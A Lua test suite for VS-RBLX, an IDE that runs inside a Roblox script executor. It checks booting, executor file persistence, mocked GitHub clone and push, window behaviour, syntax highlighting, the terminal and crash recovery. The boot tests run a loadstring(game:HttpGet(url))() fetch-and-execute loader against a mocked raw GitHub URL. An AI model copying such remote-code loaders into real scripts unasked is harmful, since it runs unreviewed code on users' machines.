-- Comprehensive Offline Test Suite for VS-RBLX (`test/run.lua`)
-- Verifies exact `loadstring(game:HttpGet(.../dist/vsrblx.lua))()` boot with ZERO host
-- loadfile fallback, Executor `writefile`/`readfile` disk persistence, Executor HTTP GitHub
-- clone/pull/commit/push, Window drag + auto-resize + 8-edge/corner player resize,
-- 17-language RichText syntax lexer, and locked-CoreGui PlayerGui fallback.

package.path = "./?.lua;./?/init.lua;test/?.lua;test/mock/?.lua;" .. package.path

local mockEnv = require("env")
local json = require("json")
local luau = require("luau")

local passed = 0
local failed = 0

local function check(name, fn)
	local ok, err = xpcall(fn, debug.traceback)
	if ok then
		passed = passed + 1
		io.write("PASS  " .. name .. "\n")
	else
		failed = failed + 1
		io.write("FAIL  " .. name .. "\n      " .. tostring(err):gsub("\n", "\n      ") .. "\n")
	end
end

local function assertEq(actual, expected, label)
	if actual ~= expected then
		error(string.format("%s: expected %s, got %s", label or "assertEq", tostring(expected), tostring(actual)), 2)
	end
end

local function assertTrue(val, label)
	if not val then
		error(string.format("%s: expected truthy, got %s", label or "assertTrue", tostring(val)), 2)
	end
end

local fhBundle = assert(io.open("dist/vsrblx.lua", "rb"), "dist/vsrblx.lua missing")
local bundleSource = fhBundle:read("*a")
fhBundle:close()

local RAW_URL = "https://raw.githubusercontent.com/TheStrongestOfTomorrow/VS-RBLX/main/dist/vsrblx.lua"

local H = mockEnv.new({ width = 1440, height = 900 })
H.onHttp(function(_req, url)
	if url == RAW_URL then
		return { StatusCode = 200, Body = bundleSource }
	end
end)

local api = nil

check("1. Boot dist/vsrblx.lua via loadstring(game:HttpGet(...))() with zero loadfile", function()
	assertEq(H.sandbox.loadfile, nil, "No host loadfile exposed in executor sandbox")
	local loaderChunk = assert(H.sandbox.loadstring(
		'return loadstring(game:HttpGet("' .. RAW_URL .. '"))()',
		"@executor"
	))
	local ok, res = pcall(loaderChunk)
	assertTrue(ok and type(res) == "table", "Executor loadstring booted cleanly: " .. tostring(res))
	api = res

	assertEq(api.version, "1.0.0", "SDK version")
	assertTrue(api.buildId:find("^1%.0%.0%-") ~= nil, "Deterministic FNV-1a build ID bound from __VSRBLX_BUILD")
	local manifestFh = assert(io.open("dist/vsrblx.manifest.json", "rb"), "dist/vsrblx.manifest.json missing")
	local manifestJson = manifestFh:read("*a")
	manifestFh:close()
	local manifest = json.decode(manifestJson)
	local expectedModules = manifest and manifest.modules and #manifest.modules or 0
	assertTrue(expectedModules > 0, "Bundle manifest lists the packaged modules")
	assertTrue(api._env.moduleTotal == expectedModules,
		string.format("All %d __VSRBLX_MODULES registered in lexical table", expectedModules))
	assertTrue(H.sandbox.getgenv().VSRBLX == api, "Registered on getgenv().VSRBLX")

	-- First-boot Master Vault onboarding modal surfaces automatically and allows opting out ("Leave Unencrypted")
	assertTrue(H.byName("VaultSetupModal") ~= nil, "First-boot Zero-Knowledge Master Vault onboarding modal appeared")
	H.click(H.byName("VaultOptOutBtn"))
	assertEq(api.config.get("vault.mode"), "off", "Opting out on first boot keeps PATs unencrypted")
	assertEq(H.byName("VaultSetupModal"), nil, "Vault onboarding modal closed cleanly")

	local gui = H.screen()
	assertTrue(gui ~= nil and gui.Name == "VSRBLX_Workbench", "ScreenGui mounted inside gethui()")
	assertTrue(H.byName("VSCodeWindow") ~= nil, "VSCodeWindow exists")
	assertTrue(H.byName("TitleBar") ~= nil, "TitleBar exists")
	assertTrue(H.byName("ActivityBar") ~= nil, "ActivityBar exists")
	assertTrue(H.byName("PrimarySideBar") ~= nil, "PrimarySideBar exists")
	assertTrue(H.byName("PrimaryEditorPane") ~= nil, "PrimaryEditorPane exists")
	assertTrue(H.byName("BottomPanelContainer") ~= nil, "BottomPanelContainer exists")
	assertTrue(H.byName("StatusBar") ~= nil, "StatusBar exists")
end)

check("2. Executor Disk Persistence via writefile / readfile", function()
	assertTrue(api.fs.isBackedByDisk(), "fsx detected executor writefile/readfile")
	assertTrue(H.sandbox.isfile("VSRBLX/workspaces/default/src/main.luau"), "Starter Luau file written to disk")

	local sampleCode = "local Players = game:GetService('Players')\nprint('Loaded', #Players:GetPlayers())\n"
	local ok = api.writeFile("src/network_client.luau", sampleCode)
	assertTrue(ok, "api.writeFile succeeded")

	local rawOnDisk = H.sandbox.readfile("VSRBLX/workspaces/default/src/network_client.luau")
	assertEq(rawOnDisk, sampleCode, "Exact bytes written via executor writefile")
	assertEq(api.readFile("src/network_client.luau"), sampleCode, "Exact bytes read via executor readfile")

	local doc = api.openFile("src/network_client.luau")
	assertTrue(doc ~= nil, "Opened document tab")
	local updatedCode = sampleCode .. "-- Saved via Ctrl+S\n"
	api.codeStore.updateContent(doc.id, updatedCode)
	assertTrue(doc.dirty == true, "Document marked dirty")

	api.runCommand("file.save")
	assertTrue(doc.dirty == false, "Document clean after save")
	assertEq(H.sandbox.readfile("VSRBLX/workspaces/default/src/network_client.luau"), updatedCode, "Ctrl+S persisted via writefile")
end)

check("3. GitHub Repository Clone, Pull & Atomic Commit/Push via Executor HTTP", function()
	local pushedCommitPayload = nil
	local patchedRefPayload = nil

	H.onHttp(function(req, url, method)
		if url == "https://api.github.com/user" then
			return { StatusCode = 200, Body = { login = "RobloxArchitect", id = 42 } }
		elseif url == "https://api.github.com/repos/OctoDev/CombatEngine" then
			return { StatusCode = 200, Body = { full_name = "OctoDev/CombatEngine", default_branch = "main" } }
		elseif url:find("/repos/OctoDev/CombatEngine/branches") then
			return { StatusCode = 200, Body = { { name = "main" }, { name = "dev" } } }
		elseif url:find("git/trees/main%?recursive=1") then
			return {
				StatusCode = 200,
				Body = {
					sha = "tree_sha_001",
					tree = {
						{ path = "README.md", type = "blob", size = 38, sha = "b1" },
						{ path = "src/sword.luau", type = "blob", size = 64, sha = "b2" },
						{ path = "web/hud.ts", type = "blob", size = 48, sha = "b3" },
					},
				},
			}
		elseif url:find("raw%.githubusercontent%.com/OctoDev/CombatEngine/main/README%.md") then
			return { StatusCode = 200, Body = "# CombatEngine\nSynced via VS-RBLX\n" }
		elseif url:find("raw%.githubusercontent%.com/OctoDev/CombatEngine/main/src/sword%.luau") then
			return { StatusCode = 200, Body = "local Sword = {}\nfunction Sword.swing() return 25 end\nreturn Sword\n" }
		elseif url:find("raw%.githubusercontent%.com/OctoDev/CombatEngine/main/web/hud%.ts") then
			return { StatusCode = 200, Body = "export const MAX_HP: number = 100;\n" }
		elseif url:find("git/ref/heads/main") then
			return { StatusCode = 200, Body = { object = { sha = "head_commit_100" } } }
		elseif url:find("git/commits/head_commit_100") then
			return { StatusCode = 200, Body = { sha = "head_commit_100", tree = { sha = "base_tree_100" } } }
		elseif url:find("git/blobs") and method == "POST" then
			return { StatusCode = 201, Body = { sha = "new_blob_sha_200" } }
		elseif url:find("git/trees$") and method == "POST" then
			return { StatusCode = 201, Body = { sha = "new_tree_sha_200" } }
		elseif url:find("git/commits$") and method == "POST" then
			pushedCommitPayload = json.decode(req.Body)
			return { StatusCode = 201, Body = { sha = "pushed_commit_9999999" } }
		elseif url:find("git/refs/heads/main") and method == "PATCH" then
			patchedRefPayload = json.decode(req.Body)
			return { StatusCode = 200, Body = { ref = "refs/heads/main" } }
		end
	end)

	local user, authErr = api.github.authenticate("ghp_mocktoken123")
	assertTrue(user ~= nil, "Authenticated GitHub PAT: " .. tostring(authErr))
	assertEq(user.login, "RobloxArchitect", "GitHub username")

	local summary, cloneErr = api.cloneRepo("OctoDev/CombatEngine")
	assertTrue(summary ~= nil, "Cloned OctoDev/CombatEngine: " .. tostring(cloneErr))
	assertEq(summary.filesWritten, 3, "Wrote 3 repo files to disk")
	assertTrue(H.sandbox.isfile("VSRBLX/workspaces/OctoDev__CombatEngine/src/sword.luau"), "Cloned Luau file exists on executor disk")

	api.writeFile("src/sword.luau", "local Sword = {}\nfunction Sword.swing() return 50 end\nreturn Sword\n")
	local st = api.git.status()
	assertEq(st.total, 1, "Git status tracked 1 modified file")

	local pushRes, pushErr = api.commitAndPush("Buff sword swing damage to 50")
	assertTrue(pushRes ~= nil, "Committed and pushed to GitHub REST API: " .. tostring(pushErr))
	assertEq(pushRes.sha, "pushed_commit_9999999", "Returned new commit SHA")
	assertEq(pushedCommitPayload.message, "Buff sword swing damage to 50", "Commit message sent in HTTP POST")
	assertEq(patchedRefPayload.sha, "pushed_commit_9999999", "Branch ref fast-forwarded via HTTP PATCH")
end)

check("4. Window Dragging, Explicit Topbar Resize Toggle (⤢ ON/OFF), Viewport Auto-Resize & 8-Direction Resizing", function()
	local winRoot = H.byName("VSCodeWindow")
	local titleBar = H.byName("TitleBar")
	local resizeBtn = H.byName("ResizeModeBtn")
	local resizeBR = H.byName("ResizeBottomRight")
	local resizeTL = H.byName("ResizeTopLeft")

	assertTrue(winRoot and titleBar and resizeBtn and resizeBR and resizeTL, "Window, ResizeModeBtn & resize handles exist")
	assertEq(api.isResizeMode(), false, "Resize Mode is OFF by default so handles never hijack moving")
	assertEq(resizeBR.Visible, false, "Resize handles hidden when Resize Mode is OFF")

	api.runCommand("window.center")
	local initX = winRoot.Position.X.Offset
	local initY = winRoot.Position.Y.Offset
	local initW = winRoot.Size.X.Offset

	-- Dragging a corner while Resize Mode is OFF does NOT resize the window!
	H.drag(resizeBR, 800, 600, 890, 650)
	assertEq(winRoot.Size.X.Offset, initW, "Corner drag ignored while Resize Mode is OFF")

	-- (A) TitleBar Dragging by Player (works freely while Resize Mode is OFF; grab open TitleBar surface at +310px)
	local grabX1 = initX + 310
	H.drag(titleBar, grabX1, initY + 14, grabX1 + 60, initY + 49)
	assertEq(winRoot.Position.X.Offset, initX + 60, "Window dragged +60px horizontally")
	assertEq(winRoot.Position.Y.Offset, initY + 35, "Window dragged +35px vertically")

	-- (B) Turn ON Resize Mode via Topbar `⤢` Button -> Push/Pull Bottom-Right & Top-Left Handles!
	H.click(resizeBtn)
	assertEq(api.isResizeMode(), true, "Topbar ⤢ button turned Resize Mode ON")
	assertEq(resizeBR.Visible, true, "Push/Pull corner handle visible when Resize Mode is ON")
	assertEq(H.byName("ResizeModeBanner").Visible, true, "ResizeModeBanner pill visible")

	-- TitleBar move-dragging is paused while Resize Mode is ON so push/pull never fights moving
	local lockedMoveX = winRoot.Position.X.Offset
	H.drag(titleBar, lockedMoveX + 310, winRoot.Position.Y.Offset + 14, lockedMoveX + 360, winRoot.Position.Y.Offset + 40)
	assertEq(winRoot.Position.X.Offset, lockedMoveX, "TitleBar move-drag paused while Resize Mode is ON")

	local preW = winRoot.Size.X.Offset
	local preH = winRoot.Size.Y.Offset
	H.drag(resizeBR, 800, 600, 890, 650)
	assertTrue(winRoot.Size.X.Offset > preW, "Bottom-Right handle expanded window width")
	assertTrue(winRoot.Size.Y.Offset > preH, "Bottom-Right handle expanded window height")

	-- (C) Player Manual Resizing via Top-Left Corner Handle
	local preTLW = winRoot.Size.X.Offset
	H.drag(resizeTL, 200, 150, 240, 170)
	assertTrue(winRoot.Size.X.Offset < preTLW, "Top-Left handle shrunk window width inward")

	-- Turn OFF Resize Mode via Topbar `⤢` Button -> Locks custom size & restores TitleBar moving!
	H.click(resizeBtn)
	assertEq(api.isResizeMode(), false, "Topbar ⤢ button turned Resize Mode OFF")
	assertEq(resizeBR.Visible, false, "Push/Pull handles hidden again")
	H.advance(0.4) -- Clear double-click window before dragging TitleBar again
	local preMove2X = winRoot.Position.X.Offset
	H.drag(titleBar, preMove2X + 310, winRoot.Position.Y.Offset + 14, preMove2X + 280, winRoot.Position.Y.Offset + 14)
	assertEq(winRoot.Position.X.Offset, preMove2X - 30, "TitleBar move-drag works immediately after turning ⤢ OFF")

	-- (D) Auto-Resize on Viewport Change (shrinking screen to 820x520)
	H.setViewport(820, 520)
	assertTrue(winRoot.Size.X.Offset <= 820, "Auto-resize clamped window width to 820px viewport")
	assertTrue(winRoot.Size.Y.Offset <= 520, "Auto-resize clamped window height to 520px viewport")

	-- (E) Maximize / Restore (`F11`)
	H.setViewport(1440, 900)
	local usable = api._env.require("ui/responsive").usableRect(0)
	api.runCommand("window.maximize")
	assertEq(winRoot.Size.X.Offset, usable.width, "Maximized fills usable viewport width")
	assertEq(winRoot.Size.Y.Offset, usable.height, "Maximized fills usable viewport height")
	api.runCommand("window.maximize")
	assertTrue(winRoot.Size.X.Offset < usable.width, "Restored previous floating bounds")
end)

check("5. 17-Language Syntax Lexer, IntelliSense, Diagnostics, Search, Formatter & Terminal", function()
	local lexer = api._env.require("runtime/code_lexer")
	local languages = api._env.require("runtime/languages")
	local intellisense = api._env.require("runtime/intellisense")
	local diagnostics = api._env.require("runtime/diagnostics")
	local formatter = api._env.require("tools/formatter")
	local terminalCmds = api._env.require("tools/terminal_cmds")

	assertTrue(#languages.list >= 17, "At least 17 language definitions registered")

	local samples = {
		luau = "local function greet(name)\n\treturn 'Hello ' .. tostring(name)\nend",
		typescript = "export interface PlayerStats { score: number; active: boolean; }",
		python = "async def fetch_data(url: str) -> dict:\n    return {'ok': True}",
		rust = "pub fn compute(v: &[i32]) -> i32 { let mut sum = 0; sum }",
		cpp = "#include <vector>\nint main() { return 0; }",
		json = '{"name": "VS-RBLX", "version": 1, "enabled": true}',
		html = '<div class="ide"><span>Hello</span></div>',
		css = ".ide { background: #1e1e1e; color: #d4d4d4; }",
		sql = "SELECT id, username FROM players WHERE score >= 100 ORDER BY score DESC;",
	}
	for langId, code in pairs(samples) do
		local cache = lexer.scan(code, langId)
		local richLine = lexer.rich(cache.lines[1], cache.spans[1], api.theme.syntax)
		assertTrue(richLine:find("<font color=", 1, true) ~= nil, "Generated RichText syntax tags for " .. langId)
	end

	local sugs = intellisense.suggest("local x = writef", 17, "luau", 8)
	assertTrue(#sugs >= 1 and sugs[1].label == "writefile", "IntelliSense suggested executor writefile")

	local badJsonDoc = api.codeStore.newUntitled('{"unclosed": [1, 2}', "json")
	local jsonDiags = diagnostics.check(badJsonDoc)
	assertTrue(#jsonDiags >= 1, "JSON syntax checker caught invalid JSON")

	local uglyJson = '{"a":1,"b":[true,false]}'
	local prettyJson = formatter.formatText(uglyJson, "json")
	assertTrue(prettyJson:find("\n", 1, true) ~= nil, "JSON formatter pretty-printed object")

	terminalCmds.execute("ls")
	terminalCmds.execute("luau return 6 * 7")
	assertTrue(terminalCmds.lines[#terminalCmds.lines]:find("42", 1, true) ~= nil, "Terminal REPL evaluated 6 * 7 = 42")

	api.runCommand("editor.toggleSplit")
	assertTrue(api.codeStore.splitOpen == true, "Split editor enabled")
	api.runCommand("editor.toggleSplit")
	assertTrue(api.codeStore.splitOpen == false, "Split editor closed")

	for _, th in ipairs(api.theme.list()) do
		assertTrue(api.setTheme(th.id), "Switched to theme " .. th.id)
	end
	api.setTheme("dark_plus")
end)

check("6. Phase 1 QoL: Ghost Opacity, Zen Mode, Seti Icons, Inline Explorer, Dirty Prompt & TODOs", function()
	-- (A) Ghost-Coding Opacity Slider (`30%–100%`)
	assertTrue(H.byName("OpacitySliderPill") ~= nil, "OpacitySliderPill mounted in TitleBar")
	assertEq(api.getOpacity(), 1.0, "Default opacity is 100%")
	api.setOpacity(0.45)
	assertEq(api.getOpacity(), 0.45, "Opacity updated to 45%")
	local editorsRegion = H.byName("EditorsRegion")
	assertTrue(math.abs(editorsRegion.BackgroundTransparency - 0.55) < 0.01, "EditorsRegion became 55% transparent without stacking")
	api.setOpacity(0.10)
	assertEq(api.getOpacity(), 0.30, "Opacity clamped at 30% minimum")
	api.runCommand("window.opacityReset")
	assertEq(api.getOpacity(), 1.0, "window.opacityReset restored 100% opacity")

	-- (B) Zen Mode (`Ctrl+Shift+Z`) enter & exact layout state restore
	local actBar = H.byName("ActivityBar")
	local sideBar = H.byName("PrimarySideBar")
	local statusBar = H.byName("StatusBar")
	local zenPill = H.byName("ZenExitPill")
	assertTrue(actBar.Visible == true and sideBar.Visible == true and statusBar.Visible == true, "Chrome visible before Zen Mode")
	api.toggleZenMode()
	assertTrue(api.app.isZenMode() == true, "Zen Mode active")
	assertTrue(actBar.Visible == false and sideBar.Visible == false and statusBar.Visible == false, "Chrome hidden in Zen Mode")
	assertTrue(zenPill.Visible == true, "Floating ZenExitPill shown")
	api.toggleZenMode()
	assertTrue(api.app.isZenMode() == false, "Zen Mode exited")
	assertTrue(actBar.Visible == true and sideBar.Visible == true and statusBar.Visible == true, "Pre-Zen layout restored")

	-- (C) Crisp Seti File Badges
	assertTrue(H.byName("SetiBadge") ~= nil, "Seti file badges rendered in Explorer & Tabs")

	-- (D) Inline Explorer Create + Validation + Inline Rename (preserving open tab)
	local tree = api.app.viewlets.explorer.fileTree
	tree.promptNewFile("src")
	assertTrue(H.byName("InlineExplorerInput") ~= nil, "Inline Explorer TextBox rendered directly inside file tree")
	local badOk, badErr = tree.commitInline("bad:name?.luau")
	assertTrue(badOk == false and badErr ~= nil, "Inline Explorer rejected invalid filename characters")
	assertTrue(H.byName("InlineErrorBanner").Visible == true, "Inline validation error banner displayed")

	local createOk, createdPath = tree.commitInline("abilities.luau")
	assertTrue(createOk == true and createdPath == "src/abilities.luau", "Inline Explorer created src/abilities.luau")
	local abilDoc = api.codeStore.findByPath("src/abilities.luau")
	assertTrue(abilDoc ~= nil, "Newly created file automatically opened in editor")
	api.codeStore.updateContent(abilDoc.id, "-- TODO: balance cooldowns\n-- FIXME: fix mana cost\nreturn { dash = 5 }\n")

	-- Inline rename open file -> keeps open tab & undo stack intact!
	assertTrue(tree.startRename("src/abilities.luau"), "Started inline rename on src/abilities.luau")
	local renOk, renPath = tree.commitInline("skills.luau")
	assertTrue(renOk == true and renPath == "src/skills.luau", "Renamed to src/skills.luau on disk")
	local renamedDoc = api.codeStore.findByPath("src/skills.luau")
	assertTrue(renamedDoc == abilDoc and renamedDoc.title == "skills.luau", "Open tab seamlessly re-bound on rename")
	assertTrue(#renamedDoc.undoStack >= 1, "Undo stack preserved across inline rename")

	-- (E) TODO / FIXME / NOTE Lexer Highlighting & Workspace Scanner
	local lexer = api._env.require("runtime/code_lexer")
	local scanned = lexer.scan(renamedDoc.content, "luau")
	local richTodo = lexer.rich(scanned.lines[1], scanned.spans[1], api.theme.syntax)
	assertTrue(richTodo:find("#ffcc00", 1, true) ~= nil, "Lexer highlighted TODO: in bold gold")
	local richFixme = lexer.rich(scanned.lines[2], scanned.spans[2], api.theme.syntax)
	assertTrue(richFixme:find("#f14c4c", 1, true) ~= nil, "Lexer highlighted FIXME: in bold red")

	local todoItems, todoCounts = api.todos.scanAll()
	assertTrue(todoCounts.total >= 2 and todoCounts.fixme >= 1 and todoCounts.todo >= 1, "todo_scanner indexed TODO & FIXME tags")
	api.runCommand("view.todos")
	assertTrue(H.byName("TodosView").Visible == true, "view.todos focused Bottom Panel TODOS tab")

	-- (F) Dirty-Tab Close Confirmation Prompt (Save / Don't Save / Cancel)
	assertTrue(renamedDoc.dirty == true, "skills.luau is dirty before close")
	local closeRes = api.codeStore.requestClose(renamedDoc.id)
	assertEq(closeRes, "prompted", "Dirty tab close opened confirmation modal instead of losing work")
	assertTrue(H.byName("ConfirmModal") ~= nil, "VS Code ConfirmModal mounted")
	-- Click "Save" (`ConfirmPrimaryBtn`) to save to disk and close cleanly
	H.click(H.byName("ConfirmPrimaryBtn"))
	assertTrue(api.codeStore.findByPath("src/skills.luau") == nil, "Tab closed after confirming Save")
	assertTrue(H.sandbox.readfile("VSRBLX/workspaces/OctoDev__CombatEngine/src/skills.luau"):find("FIXME: fix mana cost", 1, true) ~= nil, "Confirm Save persisted buffer via writefile")
end)

check("7. Combined Phase 2+3: Monaco Smart Typing, Color Picker, Clipboard 15-Ring, Visuals & Crash Recovery", function()
	-- (A) 15-Slot Persistent Clipboard Ring
	api.clipboard.clear()
	for i = 1, 18 do
		api.clipboard.copy("snippet_" .. tostring(i))
	end
	local hist = api.clipboard.list()
	assertEq(#hist, 15, "Clipboard ring capped at 15 slots")
	assertEq(hist[1].text, "snippet_18", "Most recent copy at slot 1")
	api.clipboard.copy("snippet_10")
	assertEq(api.clipboard.list()[1].text, "snippet_10", "Duplicate copy promoted to slot 1 without growing past 15")

	-- (B) Smart Typing: Auto-close pairs, Overtype, Empty-Pair Backspace, Smart Enter Indent & `{}` Expansion
	local ea = api.editorActions
	local paired, cur1 = ea.applySmartTyping("local t = ", "local t = {", 12, { langId = "luau", tabSize = 4, insertSpaces = true })
	assertEq(paired, "local t = {}", "Auto-closed { -> {}")
	assertEq(cur1, 12, "Cursor placed between { and }")

	local expanded, cur2 = ea.applySmartTyping("local t = {}", "local t = {\n}", 13, { langId = "luau", tabSize = 4, insertSpaces = true })
	assertEq(expanded, "local t = {\n    \n}", "Smart Enter between {} expanded 3-line indented block")
	assertEq(cur2, 17, "Cursor positioned at inner indent stop")

	local overtyped, cur3 = ea.applySmartTyping("call()", "call())", 7, { langId = "luau" })
	assertEq(overtyped, "call()", "Closing ) overtyped instead of duplicating")
	assertEq(cur3, 7, "Cursor stepped past closing )")

	local bsPair, cur4 = ea.applySmartTyping("call()", "call)", 5, { langId = "luau" })
	assertEq(bsPair, "call", "Backspacing opening ( in empty () removed both")
	assertEq(cur4, 5, "Cursor stayed clean after pair backspace")

	local luauIf, _ = ea.applySmartTyping("if ready then", "if ready then\n", 15, { langId = "luau", tabSize = 4, insertSpaces = true })
	assertEq(luauIf, "if ready then\n    ", "Smart Enter after Luau `then` auto-indented 4 spaces")

	-- (C) Live Editor Actions: Comment Toggle (`Ctrl+/`), Move Line, Duplicate, Delete, Undo/Redo
	api.writeFile("src/theme_demo.luau", table.concat({
		"local function paintHero(card)",
		"    local accent = Color3.fromRGB(255, 85, 119)",
		"    local glow = '#4ec9b0'",
		"    return { card = (accent) }",
		"end",
	}, "\n"))
	local demoDoc = api.openFile("src/theme_demo.luau")
	local ed = api.app.primaryEditor
	ed.box.CursorPosition = 1
	ed.box.SelectionStart = -1

	api.runCommand("editor.toggleComment")
	assertTrue(demoDoc.content:find("^%-%- local function paintHero") ~= nil, "Ctrl+/ commented Luau line")
	api.runCommand("editor.toggleComment")
	assertTrue(demoDoc.content:find("^local function paintHero") ~= nil, "Ctrl+/ uncommented Luau line")

	api.runCommand("editor.duplicateLineDown")
	local dupLines = api._env.require("runtime/util").lines(demoDoc.content)
	assertEq(dupLines[1], dupLines[2], "Shift+Alt+Down duplicated line 1")

	api.runCommand("edit.undo")
	assertEq(#api._env.require("runtime/util").lines(demoDoc.content), 5, "Ctrl+Z undid line duplication")
	api.runCommand("edit.redo")
	assertEq(#api._env.require("runtime/util").lines(demoDoc.content), 6, "Ctrl+Y redid line duplication")
	api.runCommand("edit.undo")

	-- (D) Inline Color Swatches + HSV Color Picker Format-Preserving Rewrite
	local swatch1 = H.byName("ColorSwatch_1")
	assertTrue(swatch1 ~= nil and swatch1.Visible == true, "Inline ColorSwatch_1 rendered for Color3.fromRGB(255, 85, 119)")
	H.click(swatch1)
	assertTrue(H.byName("InlineColorPicker").Visible == true, "Clicking swatch opened HSV InlineColorPicker")
	ed.colorPicker.setRgb(16, 200, 140)
	assertTrue(demoDoc.content:find("Color3.fromRGB(16, 200, 140)", 1, true) ~= nil, "HSV Color Picker rewrote Color3.fromRGB in-place")
	ed.colorPicker.close()

	-- (E) Rainbow Brackets, Indent Guides, Sticky Scroll & Inline Error Squiggles
	local lexer = api._env.require("runtime/code_lexer")
	local nestScan = lexer.scan("call(outer[inner{1}])", "luau")
	local richNest = lexer.rich(nestScan.lines[1], nestScan.spans[1], api.theme.syntax)
	assertTrue(richNest:find("#ffd700", 1, true) ~= nil and richNest:find("#da70d6", 1, true) ~= nil and richNest:find("#179fff", 1, true) ~= nil,
		"Rainbow brackets colored depth 1/2/3 in gold, orchid, and blue")

	assertTrue(H.byName("IndentGuide_1") ~= nil and H.byName("IndentGuide_1").Visible == true, "Vertical indent guides rendered")

	-- Scroll past line 1 inside `paintHero` -> Sticky Scroll bar pins `local function paintHero(card)`
	H.byName("EditorScroll").CanvasPosition = H.sandbox.Vector2.new(0, 42)
	assertTrue(H.byName("StickyScrollBar").Visible == true, "StickyScrollBar pinned enclosing function signature while scrolling")
	H.byName("EditorScroll").CanvasPosition = H.sandbox.Vector2.new(0, 0)

	-- Syntax error triggers inline squiggle underline + Error Lens
	api.codeStore.updateContent(demoDoc.id, "local broken = (\n")
	api._env.require("runtime/diagnostics").check(demoDoc)
	ed.refresh()
	assertTrue(H.byName("DiagUnderline_1") ~= nil and H.byName("DiagUnderline_1").Visible == true, "Inline error squiggle underline rendered")
	assertTrue(H.byName("ErrorLens_1") ~= nil and H.byName("ErrorLens_1").Visible == true, "Inline Error Lens message rendered")

	-- (F) Keymap Preset Switcher
	api.runCommand("workbench.keymapPreset")
	assertEq(api.config.get("keybindings.preset"), "sublime", "Cycled keymap preset to sublime")
	api.config.set("keybindings.preset", "vscode", { immediate = true })

	-- (G) Crash-Proof Session & Unsaved Draft Auto-Recovery across reboot
	api.codeStore.updateContent(demoDoc.id, "-- UNSAVED_CRASH_DRAFT_MARKER_999\nreturn true\n")
	assertTrue(demoDoc.dirty == true, "Buffer is dirty and NOT saved via Ctrl+S")
	assertTrue(api.session.saveNow() == true, "Session journal snapshot written to disk")

	-- Simulate abrupt reload with `reload = true` and verify unsaved draft is restored!
	local rebootChunk = assert(H.sandbox.loadstring(
		'return loadstring(game:HttpGet("' .. RAW_URL .. '"))({ reload = true })',
		"@executor_reboot"
	))
	local rebootedApi = rebootChunk()
	assertTrue(rebootedApi ~= nil and rebootedApi ~= api, "Fresh VSRBLX instance mounted after simulated crash")
	api = rebootedApi
	local recoveredDoc = api.codeStore.findByPath("src/theme_demo.luau")
	assertTrue(recoveredDoc ~= nil and recoveredDoc.dirty == true, "Session journal reopened dirty tab")
	assertTrue(recoveredDoc.content:find("UNSAVED_CRASH_DRAFT_MARKER_999", 1, true) ~= nil, "Exact unsaved draft content recovered after reboot!")
end)

check("8. Combined Sprint 3: Multi-Session Terminal, Roblox LogService & Eyedropper, Bundler, Side-by-Side Diff, Gist & Settings Sync", function()
	-- (A) Multi-Session Terminal + UNIX CLI + History + Tab Autocomplete
	local sess1 = api.terminal.activeSession()
	local okTerm, sess2 = api.runCommand("terminal.newSession")
	assertTrue(okTerm and sess2 ~= nil and sess2.id ~= sess1.id, "Created second terminal session")
	assertEq(#api.terminal.sessions, 2, "Two concurrent terminal sessions active")

	api.terminal.execute('echo "return { answer = 42 }" > src/helper_mod.luau')
	assertTrue(api.readFile("src/helper_mod.luau"):find("answer = 42", 1, true) ~= nil, "Terminal echo > redirection wrote src/helper_mod.luau")
	api.terminal.execute("cp src/helper_mod.luau src/helper_copy.luau")
	assertTrue(api.workspace.exists("src/helper_copy.luau"), "Terminal cp copied file on disk")
	api.terminal.execute("mv src/helper_copy.luau src/helper_renamed.luau")
	assertTrue(api.workspace.exists("src/helper_renamed.luau") and not api.workspace.exists("src/helper_copy.luau"), "Terminal mv renamed file on disk")
	api.terminal.execute("tree src")
	api.terminal.execute("ls -l src")
	api.terminal.execute("wc src/helper_mod.luau")
	api.terminal.execute("grep answer")

	assertEq(api.terminal.historyPrev(), "grep answer", "Terminal Up-arrow history recalled last command")
	assertEq(api.terminal.historyPrev(), "wc src/helper_mod.luau", "Terminal Up-arrow history walked backward")
	assertEq(api.terminal.historyNext(), "grep answer", "Terminal Down-arrow history walked forward")

	local compCmd = api.terminal.autocomplete("bun")
	assertEq(compCmd, "bundle", "Tab autocomplete expanded `bun` -> `bundle`")
	local compGitPrefix = api.terminal.autocomplete("git st")
	assertEq(compGitPrefix, "git sta", "Tab autocomplete expanded common prefix `git st` -> `git sta` (stage/status)")
	local compGit = api.terminal.autocomplete("git stag")
	assertEq(compGit, "git stage", "Tab autocomplete expanded `git stag` -> `git stage`")
	local compPath = api.terminal.autocomplete("cat src/helper_r")
	assertEq(compPath, "cat src/helper_renamed.luau", "Tab autocomplete expanded workspace file path")

	assertTrue(api.terminal.closeSession(sess2.id) == true, "Closed second terminal session")
	assertEq(api.terminal.activeSessionId, sess1.id, "Returned to primary terminal session")

	-- (B) Live Roblox LogService Stream + Clickable Stack-Trace Jump
	api.writeFile("src/stack_target.luau", "local a = 1\nlocal b = 2\nerror('boom')\n")
	H.logService.MessageOut:Fire("[string \"src/stack_target.luau\"]:3: attempt to index nil", H.Enum.MessageType.MessageError)
	local rblxLogs = api._env.require("runtime/log").list("roblox")
	assertTrue(#rblxLogs >= 1, "LogService.MessageOut streamed error into roblox output channel")
	local jumped = api.robloxConsole.jumpToLogEntry(rblxLogs[#rblxLogs])
	assertTrue(jumped == true, "Clicked stack trace jumped to matching workspace file")
	assertEq(api.codeStore.active().path, "src/stack_target.luau", "Opened stack trace target file")
	assertEq(api.codeStore.active().view.line, 3, "Jumped directly to error line 3")

	-- (C) Roblox DataModel Luau Path Generator, CLI & 3D Eyedropper Instance Picker
	local brickPath = api.robloxExplorer.luauPathOf(H.killBrick)
	assertEq(brickPath, 'workspace.ArenaMap["Lava Platform"]', "Generated bracket-escaped Luau path for 3D Part")
	local resolvedInst = api.robloxExplorer.resolvePath('workspace.ArenaMap["Lava Platform"]')
	assertTrue(resolvedInst == H.killBrick, "robloxExplorer.resolvePath resolved bracketed path back to Part")
	local props = api.robloxExplorer.inspectProperties(H.killBrick)
	assertTrue(#props >= 3, "robloxExplorer.inspectProperties extracted Instance properties")

	local scratchDoc = api.openFile("src/eyetest.luau") or api.codeStore.newUntitled("", "luau")
	api.writeFile("src/eyetest.luau", "local part = ")
	scratchDoc = api.openFile("src/eyetest.luau", { reloadFromDisk = true })
	api.app.primaryEditor.box.CursorPosition = #scratchDoc.content + 1
	api.app.primaryEditor.box.SelectionStart = -1

	api.runCommand("roblox.pickInstance")
	assertTrue(api.instancePicker.active == true, "Eyedropper mode activated and temporarily hid main window")
	-- Simulate clicking in 3D viewport where mouse.Target == H.killBrick
